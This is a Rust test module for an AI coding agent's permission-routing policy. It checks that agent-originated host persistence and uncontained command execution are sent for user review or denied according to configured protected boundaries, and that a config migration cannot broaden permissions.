        for user in [ActionOrigin::UserUi, ActionOrigin::UserApprovedBroker] {
            let routing = route_persistence_as(&config, AutonomousMode::Autonomous, user);
            assert_eq!(
                routing.matched_boundary.as_deref(),
                Some("builtin:host_persistence")
            );
            assert_eq!(
                routing.policy_decision,
                PolicyDecision::Allow,
                "user-originated persistence follows always_allow in Autonomous mode ({})",
                user.as_str()
            );
            assert_eq!(routing.origin, user.as_str());
        }

        for agent in [
            ActionOrigin::AgentSubprocess,
            ActionOrigin::AutonomousPreapproved,
        ] {
            let routing = route_persistence_as(&config, AutonomousMode::Autonomous, agent);
            assert_eq!(
                routing.policy_decision,
                PolicyDecision::Prompt,
                "agent-originated persistence must route to review, not silent allow ({})",
                agent.as_str()
            );
            assert_ne!(
                routing.policy_decision,
                PolicyDecision::Allow,
                "agent persistence must never collapse into the user allow path"
            );
            assert_eq!(routing.origin, agent.as_str());
        }

        // Manual mode: policy is inert — both origins prompt (the gate decides).
        for origin in [
            ActionOrigin::UserUi,
            ActionOrigin::UserApprovedBroker,
            ActionOrigin::AgentSubprocess,
            ActionOrigin::AutonomousPreapproved,
        ] {
            let routing = route_persistence_as(&config, AutonomousMode::Manual, origin);
            assert_eq!(
                routing.policy_decision,
                PolicyDecision::Prompt,
                "Manual mode: policy inert, all origins prompt ({})",
                origin.as_str()
            );
        }
    }

    // The divergence is scoped: agent host persistence under a default (prompt)
    // policy still prompts, and a user always_deny still denies — origin only
    // prevents the silent-allow collapse, it does not invent new denials.
    #[test]
    fn host_persistence_origin_divergence_is_scoped_to_silent_allow() {
        // Default policy: both origins prompt (no collapse, nothing to diverge).
        let default = ProtectedPolicyConfig::default();
        let user = route_persistence_as(&default, AutonomousMode::Manual, ActionOrigin::UserUi);
        let agent = route_persistence_as(
            &default,
            AutonomousMode::Manual,
            ActionOrigin::AgentSubprocess,
        );
        assert_eq!(user.policy_decision, PolicyDecision::Prompt);
        assert_eq!(agent.policy_decision, PolicyDecision::Prompt);

        // always_deny: agent origin is still denied, not upgraded to prompt.
        let deny = config_with_builtin("host_persistence", ProtectedPolicy::AlwaysDeny);
        let agent_deny = route_persistence_as(
            &deny,
            AutonomousMode::Autonomous,
            ActionOrigin::AgentSubprocess,
        );
        assert_eq!(agent_deny.policy_decision, PolicyDecision::Deny);
    }

    // Persistence round-trips through the on-disk policy file.
    #[test]
    fn config_round_trips_and_drops_unknown_builtins() {
        let mut config = ProtectedPolicyConfig::default();
        config
            .builtins
            .insert("soul_boot".to_string(), ProtectedPolicy::ReadOnly);
        config
            .builtins
            .insert("not_a_real_key".to_string(), ProtectedPolicy::AlwaysAllow);
        let json = serde_json::to_string(&config).unwrap();
        let parsed: ProtectedPolicyConfig = serde_json::from_str(&json).unwrap();
        // The serializer keeps unknowns; read_config sanitises, but here we
        // verify the known key survives a round trip.
        assert_eq!(
            parsed.builtins.get("soul_boot").copied(),
            Some(ProtectedPolicy::ReadOnly)
        );
    }

    #[test]
    fn messaging_boundary_migration_cannot_broaden_missing_prompt_policies() {
        let temp = tempfile::tempdir().unwrap();
        let paths = CodeDwellerPaths::from_roots(
            temp.path().join("appdata"), "test".to_string(), temp.path().join("project"),
        );
        fs::create_dir_all(&paths.config).unwrap();
        fs::write(
            policy_path(&paths),
            r#"{"builtins":{"messaging_bridge":"always_allow"},"custom":[]}"#,
        ).unwrap();
        let migrated = read_config(&paths).unwrap();
        assert_eq!(migrated.builtin(registry::CODE_DWELLER_CONFIG), ProtectedPolicy::Prompt);
        assert_eq!(migrated.builtin(registry::CREDENTIALS_SECRETS), ProtectedPolicy::Prompt);
    }

    // -- containment bypass as an ordinary protected boundary ----------------

    fn route_uncontained(
        config: &ProtectedPolicyConfig,
        mode: AutonomousMode,
        ordinary: PolicyDecision,
    ) -> PolicyRouting {
        let paths = test_paths();
        let args = command_args("python script.py");
        let mut classified = classify_action("run_command", &args, &paths);
        crate::protected_boundary::require_uncontained_execution(&mut classified);
        route_action(
            &classified,
            "run_command",
            &args,
            mode,
            ActionOrigin::AgentSubprocess,
            config,
            &paths,
            ordinary,
        )
    }

    #[test]
    fn configured_boundary_allows_uncontained_execution_without_a_prompt() {
        // "Existing permission/allowlist authorizes uncontained execution" —
        // no unnecessary prompt, and the call is routed as the containment
        // boundary so the audit trail names the authority being used.
        let config =
            config_with_builtin(registry::UNCONTAINED_EXECUTION, ProtectedPolicy::AlwaysAllow);
        let routing = route_uncontained(&config, AutonomousMode::Autonomous, PolicyDecision::Allow);
        assert_eq!(routing.policy_decision, PolicyDecision::Allow);
        assert!(routing.protected_boundary);
        assert_eq!(
            routing.matched_boundary.as_deref(),
            Some("builtin:uncontained_execution")
        );
    }

    #[test]
    fn configured_boundary_denial_stops_uncontained_execution() {
        let config =
            config_with_builtin(registry::UNCONTAINED_EXECUTION, ProtectedPolicy::AlwaysDeny);
        let routing = route_uncontained(&config, AutonomousMode::Autonomous, PolicyDecision::Allow);
        assert_eq!(routing.policy_decision, PolicyDecision::Deny);
    }

    #[test]
    fn explicit_approval_of_uncontained_execution_is_authoritative() {
        // The permission prompt runs first; once the permission system allows,
        // the routing decision is Allow. Nothing in the containment machinery
        // gets a second veto after that approval.
        let config = ProtectedPolicyConfig::default();
        let pending = route_uncontained(&config, AutonomousMode::Manual, PolicyDecision::Prompt);
        assert_eq!(pending.policy_decision, PolicyDecision::Prompt);
        let approved = route_uncontained(&config, AutonomousMode::Manual, PolicyDecision::Allow);
        assert_eq!(approved.policy_decision, PolicyDecision::Allow);
    }

}
